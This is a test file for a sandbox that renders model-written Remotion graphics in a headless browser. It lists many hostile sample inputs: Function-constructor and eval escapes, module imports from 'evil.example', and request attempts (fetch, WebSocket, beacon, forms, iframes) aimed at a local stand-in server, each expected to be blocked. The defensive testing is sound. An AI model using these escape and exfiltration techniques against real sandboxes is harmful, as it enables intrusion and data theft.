// Motion graphics that a model wrote (SPEC.md §7.10). The code counts as
// hostile, so most of this tries to get out: past the check of the tree, past
// the check of the page, and past the browser's settings. Everything is drawn
// by the worker's real browser, and nothing leaves this machine.
import { execFileSync } from "node:child_process";
import { mkdtemp, readdir, readFile, rm } from "node:fs/promises";
import { createServer, type Server } from "node:net";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import type { GraphicProps } from "../packages/remotion/src/graphic/index.ts";
import { compileGraphic, MAX_SOURCE_LENGTH } from "../workers/media-worker/src/graphic/compile.ts";
import { drawGraphic, drawScript } from "../workers/media-worker/src/graphic/job.ts";
import type { WorkerEnv } from "../workers/media-worker/src/env.ts";
import { mediaTools } from "./fixtures/media.ts";
import { findRenderBrowser, makeBundle } from "./fixtures/render-browser.ts";

vi.setConfig({ testTimeout: 180_000, hookTimeout: 180_000 });

const env = { ...mediaTools, ...findRenderBrowser() } as unknown as WorkerEnv;
const never = new AbortController().signal;
const [WIDTH, HEIGHT, FRAMES] = [240, 160, 20];
const graphic: GraphicProps = {
  width: WIDTH, height: HEIGHT, durationInFrames: FRAMES,
  colors: { background: "#FAF7F1", text: "#1A1714", muted: "#6F6557", accent: "#D9480F", line: "#E4DDD0", card: "#FFFFFF", second: "#1A1714" },
  fonts: { main: "'ReelChemy Sans'", hand: "'ReelChemy Script'", narrow: "'ReelChemy Narrow'" },
  words: [{ text: "forty", startFrame: 2, endFrame: 8 }, { text: "minutes", startFrame: 8, endFrame: 16 }],
};

let directory = "";
beforeAll(makeBundle);
beforeEach(async () => {
  directory = await mkdtemp(path.join(os.tmpdir(), "reelchemy-graphic-test-"));
  return () => rm(directory, { recursive: true, force: true });
});

/** A whole drawing around the one thing that a test is about. */
const inside = (jsx: string, before = "", imports = "") => `${imports}
import { useCurrentFrame } from "remotion";
${before}
export default function Drawing({ width, height, colors, words }) {
  const frame = useCurrentFrame();
  return <svg width={width} height={height}><rect width={width} height={height} fill={colors.accent} />${jsx}</svg>;
}`;
const GOOD = inside(`{words.map((word, i) => <text key={i} x={10} y={40 + i * 50} fontSize={30} opacity={frame >= word.startFrame ? 1 : 0}>{word.text}</text>)}`);

describe("the tree of the code", () => {
  const problemsOf = async (source: string) => {
    const result = await compileGraphic(source);
    return result.ok ? [] : result.problems;
  };

  it("lets a normal drawing through", async () => {
    const source = `
      import React, { useMemo, type FC } from "react";
      import { AbsoluteFill, Easing, interpolate, spring, useCurrentFrame, useVideoConfig } from "remotion";
      type Word = { text: string; startFrame: number };
      interface Props { width: number; height: number; words: Word[]; colors: Record<string, string> }
      const clamp = { extrapolateLeft: "clamp", extrapolateRight: "clamp" } as const;
      const Bar: FC<{ x: number; tall: number }> = ({ x, tall, ...rest }) => <><rect x={x} y={-tall} width={10} height={tall} {...rest} /></>;
      // A comment about window and fetch is no use of them.
      export default function Drawing({ width, height, words, colors: { accent, ...others } }: Props) {
        const frame = useCurrentFrame();
        const { fps } = useVideoConfig();
        const xs = useMemo(() => Array.from({ length: 5 }, (_, i) => i * 20), []);
        let total = 0;
        for (const x of xs) total += x;
        const grown = spring({ frame, fps, config: { damping: 200 } });
        const top = Math.max(...xs) + interpolate(frame, [0, 10], [0, 1], { ...clamp, easing: Easing.out(Easing.cubic) });
        const at = words[Math.min(words.length - 1, 1)]!;
        return (
          <AbsoluteFill style={{ fontWeight: 700, transform: \`translateX(\${top}px)\` }}>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox={\`0 0 \${width} \${height}\`}>
              <defs><linearGradient id="fade"><stop offset="0" stopColor={accent} /></linearGradient></defs>
              {xs.map((x, i) => <Bar key={i} x={x} tall={xs[i]! * grown} fill="url(#fade)" />)}
              <text style={{ fill: others.text }}>{at.text} {total}</text>
            </svg>
          </AbsoluteFill>
        );
      }`;
    expect(await compileGraphic(source)).toMatchObject({ ok: true });
  });

  const hostile: [string, string][] = [
    ["fetch", inside("", `fetch("x");`)],
    ["eval", inside("", `eval("1");`)],
    ["a call of eval through brackets", inside("", `(0, eval)("1");`)],
    ["Function", inside("", `new Function("return 1")();`)],
    ["the constructor of a function", inside("", `const make = (() => 1).constructor;`)],
    ["the constructor in brackets", inside("", `const make = (() => 1)["constructor"];`)],
    ["the constructor by destructuring", inside("", `const { constructor: make } = () => 1;`)],
    ["the constructor by a name in quotes", inside("", `const { "constructor": make } = () => 1;`)],
    ["the constructor by a computed name", inside("", `const { ["constr" + "uctor"]: make } = () => 1;`)],
    ["the constructor written with escapes", inside("", `const make = (() => 1).\\u0063onstructor;`)],
    ["window written with escapes", inside("", `const w = w\\u0069ndow;`)],
    ["window", inside("", `window.name;`)],
    ["window as a name of its own", inside("", `const window = 1;`)],
    ["globalThis", inside("", `const g = globalThis;`)],
    ["self", inside("", `self.x;`)],
    ["document", inside("", `document.title;`)],
    ["parent", inside("", `parent.length;`)],
    ["a page name that another function declares", inside("", `const f = (parent) => parent; parent.length;`)],
    ["a block name used outside its block", inside("", `{ const top = 1; } top.length;`)],
    ["location", inside("", `location.href;`)],
    ["a page name that is assigned", inside("", `location = "x";`)],
    ["localStorage", inside("", `localStorage.x;`)],
    ["a timer", inside("", `setTimeout(() => 1, 1);`)],
    ["requestAnimationFrame", inside("", `requestAnimationFrame(() => 1);`)],
    ["Math.random", inside("", `Math.random();`)],
    ["Math under another name", inside("", `const M = Math;`)],
    ["Math taken apart", inside("", `const { random } = Math;`)],
    ["Math in brackets", inside("", `Math["random"]();`)],
    ["Date", inside("", `Date.now();`)],
    ["Object.getPrototypeOf", inside("", `Object.getPrototypeOf(1);`)],
    ["Object.assign", inside("", `Object.assign({}, {});`)],
    ["Symbol", inside("", `Symbol.for("x");`)],
    ["Reflect", inside("", `Reflect.ownKeys({});`)],
    ["a prototype", inside("", `Array.prototype.x = 1;`)],
    ["__proto__", inside("", `const a = { __proto__: null };`)],
    ["this", inside("", `const f = function () { return this; };`)],
    ["arguments", inside("", `const f = function () { return arguments; };`)],
    ["import()", inside("", `import("react");`)],
    ["import.meta", inside("", `import.meta;`)],
    ["require", inside("", `require("fs");`)],
    ["await", inside("", `await 1;`)],
    ["an async function", inside("", `const f = async () => 1;`)],
    ["a generator", inside("", `const f = function* () { yield 1; };`)],
    ["a class", inside("", `class A { x = 1; }`)],
    ["a tagged template", inside("", "const f = (x) => x; f`x`;")],
    ["a getter", inside("", `const a = { get x() { return 1; } };`)],
    ["with, try and labels", inside("", `try { a: 1; } catch {}`)],
    ["the helper for JSX under another name", inside("", `const make = __draw;`)],
    ["a helper that is replaced", inside("", `const __at = (x) => x;`)],
    ["another module", inside("", `fs;`, `import fs from "node:fs";`)],
    ["a module by address", inside("", `x;`, `import x from "https://evil.example/x.js";`)],
    ["a module without names", inside("", "", `import "react";`)],
    ["the whole of remotion", inside("", "", `import * as R from "remotion"; R.staticFile("x");`)],
    ["the default of react", inside("", `React.createElement("a");`, `import React from "react";`)],
    ["react-dom", inside("", `createPortal(1);`, `import { createPortal } from "react-dom";`)],
    ["another jsx runtime", `/** @jsxRuntime automatic @jsxImportSource evil */${inside("")}`],
    ["an export of another module", `${inside("")}\nexport * from "remotion";`],
    ["a second export", `${inside("")}\nexport const more = 1;`],
    ["no export", `import { useCurrentFrame } from "remotion"; useCurrentFrame();`],
    ...["staticFile", "delayRender", "Img", "Video", "Audio", "OffthreadVideo", "IFrame", "getInputProps", "Sequence", "Internals", "prefetch"].map((name): [string, string] => [`remotion's ${name}`, inside("", `${name};`, `import { ${name} } from "remotion";`)]),
    ...["useEffect", "useLayoutEffect", "useRef", "useState", "lazy", "createElement", "cloneElement", "use", "createRef"].map((name): [string, string] => [`react's ${name}`, inside("", `${name};`, `import { ${name} } from "react";`)]),
    ["an address", inside(`<text>{"https://evil.example"}</text>`)],
    ["an address in a style", inside(`<g style={{ fill: "url(x.svg#a)" }} />`)],
    ["dangerouslySetInnerHTML", inside(`<g dangerouslySetInnerHTML={{ __html: "x" }} />`)],
    ["dangerouslySetInnerHTML through a spread", inside(`<g {...{ dangerouslySetInnerHTML: { __html: "x" } }} />`)],
    ["a ref", inside(`<g ref={(node) => node.x} />`)],
    ["a name of the page's network as a key", inside("", `const a = { XMLHttpRequest: 1 };`)],
  ];
  it.each(hostile)("refuses %s", async (_, source) => {
    expect(await problemsOf(source)).not.toEqual([]);
  });

  it("says where a mistake is, and refuses what is too long or nested too deeply", async () => {
    expect(await problemsOf(inside("", "const x = <a"))).toEqual([expect.stringMatching(/line \d+/)]);
    expect(await problemsOf(inside("", "Math.random();"))).toEqual([expect.stringMatching(/use only these of Math.*Math\.random/)]);
    expect(await problemsOf(`${GOOD}//${"x".repeat(MAX_SOURCE_LENGTH)}`)).toEqual([expect.stringMatching(/longer than/)]);
    expect(await problemsOf(inside("", `const a = ${"[".repeat(9_000)}${"]".repeat(9_000)};`))).not.toEqual([]);
  });

  it("puts a check of the page around everything in square brackets", async () => {
    const result = await compileGraphic(inside("", `const a = [[1]]; const i = 0; const b = a[i][a[0][i]]; const c = a[(i, "x")];`));
    expect(result).toMatchObject({ ok: true, script: expect.stringContaining("a[__at((i))][__at((a[0][__at((i))]))]") });
    expect(result).toMatchObject({ script: expect.stringContaining('a[__at((i, "x"))]') });
  });
});

const draw = (source: string, more: Partial<GraphicProps> = {}) => drawGraphic(env, { source, graphic: { ...graphic, ...more }, wantsFilm: false }, directory, never);

describe("the page", () => {
  it("draws three stills, and refuses an empty drawing", async () => {
    const result = await draw(GOOD);
    expect(result).toMatchObject({ ok: true, film: null });
    expect(result.ok && result.stills).toHaveLength(3);
    expect(await draw(`export default () => null;`)).toMatchObject({ ok: false, code: "empty" });
  });

  // All of these pass the check of the tree, because only the page knows the names.
  it.each([
    ["a tag in a variable", inside("<Tag />", `const Tag = "ifr" + "ame";`), /<iframe> is not allowed/],
    ["a tag that is no component", inside("<Tag />", `const Tag = { a: 1 };`), /not a component/],
    ["an image", inside(`<image href="#a" />`), /<image> is not allowed/],
    ["a foreign object", inside(`<foreignObject />`), /not allowed/],
    ["a script", inside(`<script>{"1"}</script>`), /<script> is not allowed/],
    ["a style sheet", inside(`<style>{"* { color: red }"}</style>`), /<style> is not allowed/],
    ["a handler", inside(`<g onLoad={() => 1} />`), /"onLoad" is not allowed/],
    ["a use of another file", inside(`<use href="x.svg#a" />`), /may only name an id/],
    ["a style put together", inside(`<g style={{ mask: ["u", "rl(//evil.example)"].join("") }} />`), /not allowed/],
    ["a style with escapes", inside(`<g style={{ mask: "u\\\\72l(x)" }} />`), /not allowed/],
    ["an attribute put together", inside(`<g fill={["u", "rl(x)"].join("")} />`), /not allowed/],
    ["an animation of the browser", inside(`<g style={{ animationName: "x" }} />`), /Work everything out from the frame/],
    ["an element built by hand", inside(`{fake}`, `const fake = { ...<g />, type: "iframe" };`), /only JSX/],
    ["an element put into a list later", inside(`{list}`, `const list = [<g key="a" />]; const kept = <g>{list}</g>; list.push({ ...<g />, type: "iframe" });`), /only JSX/],
    ["a name in square brackets", inside("", `const key = "constr" + "uctor"; const make = (() => 1)[key];`), /only a number/],
    ["an object that calls itself a number", inside("", `const key = { valueOf: () => 1, toString: () => "constr" + "uctor" }; const make = (() => 1)[key];`), /only a number/],
    ["a mistake while it draws", inside("{words.nothing.length}"), /undefined/],
  ])("stops %s", async (_, source, problem) => {
    expect((await compileGraphic(source)).ok).toBe(true);
    expect(await draw(source)).toMatchObject({ ok: false, code: "broken", problems: [expect.stringMatching(problem)] });
  });

  it("keeps an element as it was when it was checked", async () => {
    const source = inside(`{kept}`, `const kept = <g><rect /></g>; kept.type = "iframe";`);
    expect(await draw(source)).toMatchObject({ ok: false, code: "broken", problems: [expect.stringMatching(/read only/)] });
  });

  it("ends a loop that never ends, and no browser stays behind", async () => {
    const browsers = () => execFileSync("ps", ["-eo", "args"], { encoding: "utf8" }).split("\n").filter((line) => line.includes(directory)).length;
    for (const source of [inside("", "while (true) {}"), inside("{(() => { while (frame > 3) {} return null; })()}")]) {
      expect(await draw(source)).toMatchObject({ ok: false, problems: [expect.stringMatching(/too long/)] });
    }
    expect(browsers()).toBe(0);
    // The same if the worker gives up first.
    const stopping = new AbortController();
    const drawing = drawGraphic(env, { source: inside("", "while (true) {}"), graphic, wantsFilm: false }, directory, stopping.signal);
    setTimeout(() => stopping.abort(new Error("deadline")), 4_000);
    await expect(drawing).rejects.toThrow("deadline");
    expect(browsers()).toBe(0);
  });
});

describe("the walls behind the check", () => {
  let victim: Server;
  let port = 0;
  let hits: string[] = [];
  beforeAll(async () => {
    // Stands for every other program on this machine, such as Remotion's server with its /proxy.
    victim = createServer((socket) => {
      hits.push("connected");
      socket.on("data", (data) => hits.push(data.toString("latin1").slice(0, 80)));
      socket.on("error", () => undefined);
    });
    await new Promise<void>((resolve) => victim.listen(0, "127.0.0.1", resolve));
    port = (victim.address() as AddressInfo).port;
  });
  afterAll(() => void victim.close());

  /** Runs any code at all in the page, as if the check of the tree had missed it. What it throws is told. */
  const unchecked = (code: string) =>
    drawScript(env, { script: `__drawing(function (__draw) { return function () { ${code} }; });`, graphic, wantsFilm: false }, directory, never);

  it("lets no request out, whatever is tried", async () => {
    hits = [];
    const to = `127.0.0.1:${port}`;
    const attempts = `
      const tried = [];
      const attempt = (name, work) => { try { work(); tried.push(name); } catch (error) { tried.push(name + " threw"); } };
      const add = (tag, fields) => { const node = document.createElement(tag); Object.assign(node, fields); document.body.append(node); return node; };
      attempt("fetch", () => fetch("http://${to}/fetch", { mode: "no-cors" }).catch(() => {}));
      attempt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "http://${to}/xhr"); x.send(); });
      attempt("beacon", () => navigator.sendBeacon("http://${to}/beacon", "x"));
      attempt("socket", () => new WebSocket("ws://${to}/socket"));
      attempt("events", () => new EventSource("http://${to}/events"));
      attempt("image", () => { new Image().src = "http://${to}/image"; });
      attempt("script", () => add("script", { src: "http://${to}/script" }));
      attempt("frame", () => add("iframe", { src: "http://${to}/frame" }));
      attempt("srcdoc", () => add("iframe", { srcdoc: "<img src='http://${to}/srcdoc'>" }));
      attempt("object", () => add("object", { data: "http://${to}/object" }));
      attempt("sheet", () => add("link", { rel: "stylesheet", href: "http://${to}/sheet" }));
      attempt("preconnect", () => add("link", { rel: "preconnect", href: "http://${to}" }));
      attempt("prefetch", () => add("link", { rel: "prefetch", href: "http://${to}/prefetch" }));
      attempt("preload", () => add("link", { rel: "preload", as: "image", href: "http://${to}/preload" }));
      attempt("font", () => new FontFace("x", "url(http://${to}/font)").load().catch(() => {}));
      attempt("form", () => { const form = add("form", { action: "http://${to}/form", method: "POST" }); form.submit(); });
      attempt("popup", () => window.open("http://${to}/popup"));
      attempt("import", () => import("http://${to}/import").catch(() => {}));
      attempt("top", () => { window.top.location.href = "http://${to}/top"; });
      attempt("leave", () => { window.location.href = "http://${to}/leave"; });
      return tried.join();`;
    // It is drawn as a text, so the drawing itself goes on. Only what arrives at the other program counts.
    await unchecked(attempts);
    expect(hits).toEqual([]);
  });

  it("does not reach another program even without the policy of the page", async () => {
    // The gate alone: the browser of a drawing, on a page of ours without any policy.
    const { withGate } = await import("../workers/media-worker/src/graphic/gate.ts");
    const { openBrowser } = await import("../workers/media-worker/node_modules/@remotion/renderer/dist/index.js");
    hits = [];
    await withGate(directory, "", async (gate) => {
      const browser = await openBrowser("chrome", { browserExecutable: env.RENDER_BROWSER_PATH ?? null, chromeMode: "headless-shell", chromiumOptions: { flags: gate.flags } });
      try {
        const page = await browser.newPage({ context: () => null, logLevel: "error", indent: false, pageIndex: 0, onBrowserLog: null, onLog: () => {} });
        for (const host of ["127.0.0.1", "localhost", "[::1]"]) {
          await page.goto({ url: `http://${host}:${port}/direct`, timeout: 5_000 }).catch(() => null);
        }
        await page.evaluateHandle(`fetch("http://127.0.0.1:${port}/fetch", { mode: "no-cors" }).catch(() => 0)`).catch(() => null);
        await page.evaluateHandle(`new Promise((resolve) => { const s = new WebSocket("ws://127.0.0.1:${port}/s"); s.onerror = s.onopen = () => resolve(1); })`).catch(() => null);
        expect(gate.refused).toBeGreaterThanOrEqual(4);
      } finally {
        await browser.close({ silent: true });
      }
    });
    expect(hits).toEqual([]);
  });

  it("tells the drawing nothing about the page around it, and leaves it no way to talk", async () => {
    const result = await unchecked(`
      const reach = (work) => { try { return String(work()); } catch { return "blocked"; } };
      throw new Error([
        window.origin, reach(() => parent.document.title), reach(() => parent.location.href), reach(() => parent.remotion_inputProps), reach(() => localStorage.length),
        reach(() => document.cookie), reach(() => eval("1 + 1")), reach(() => new Function("return 1")()),
        typeof RTCPeerConnection, typeof Worker, typeof WebTransport, typeof process?.versions, typeof require,
      ].join("|"));`);
    expect(result).toMatchObject({
      ok: false,
      problems: ["null|blocked|blocked|blocked|blocked|blocked|blocked|blocked|undefined|undefined|undefined|undefined|undefined"],
    });
  });

  it("does not believe the drawing that it is done, and shows no other page", async () => {
    // It may lie about a frame, but it can neither cancel the policy nor become another page.
    const result = await unchecked(`parent.postMessage({ type: "drawn", frame: 999, more: "x" }, "*"); parent.postMessage("nonsense", "*"); return __draw("rect", null);`);
    expect(result).toMatchObject({ ok: false, code: "empty" });
  });
});

it("makes a film that is see-through, with every frame at its time", async () => {
  const source = `
    import { useCurrentFrame } from "remotion";
    export default function Drawing({ width, height, durationInFrames }) {
      const frame = useCurrentFrame();
      return <svg width={width} height={height}>
        <rect width={((frame + 1) * width) / durationInFrames} height={40} fill="#ff0000" />
        <rect y={80} width={width} height={80} fill="#0000ff" opacity={0.5} />
      </svg>;
    }`;
  const result = await drawGraphic(env, { source, graphic, wantsFilm: true }, directory, never);
  expect(result).toMatchObject({ ok: true, stills: [], film: { width: WIDTH, height: HEIGHT, durationMs: Math.round((32 * 1000) / 30) } });
  const pixels = execFileSync(env.FFMPEG_PATH, ["-v", "error", "-c:v", "libvpx", "-i", path.join(directory, "graphic.webm"), "-f", "rawvideo", "-pix_fmt", "rgba", "-"], { maxBuffer: 50_000_000 });
  const size = WIDTH * HEIGHT * 4;
  expect(pixels.length / size).toBe(FRAMES + 12);
  const alpha = (frame: number, x: number, y: number) => pixels[frame * size + (y * WIDTH + x) * 4 + 3]!;
  for (let frame = 0; frame < FRAMES + 12; frame += 1) {
    const wide = Array.from({ length: WIDTH }, (_, x) => alpha(frame, x, 20)).filter((value) => value > 127).length;
    // After the scene its last frame stays.
    expect(Math.abs(wide - (Math.min(frame + 1, FRAMES) * WIDTH) / FRAMES), `frame ${frame}`).toBeLessThanOrEqual(2);
    expect(alpha(frame, 120, 60)).toBeLessThan(5);
    expect(Math.abs(alpha(frame, 120, 120) - 128)).toBeLessThan(6);
  }
  // At fixed places, so that the colors and the transparency have them together. Chrome cannot seek otherwise.
  const flags = execFileSync(env.FFPROBE_PATH, ["-v", "error", "-show_entries", "packet=flags", "-of", "csv=p=0", path.join(directory, "graphic.webm")], { encoding: "utf8" });
  expect(flags.trim().split("\n").flatMap((one, frame) => (one.startsWith("K") ? [frame] : []))).toEqual([0, 15, 30]);
  // Nothing but the film is left, so the browser took its folder with it.
  expect((await readdir(directory)).filter((name) => name.endsWith(".webm"))).toEqual(["graphic.webm"]);
  expect((await readFile(path.join(directory, "graphic.webm"))).length).toBe(result.ok && result.film ? result.film.bytes : -1);
});
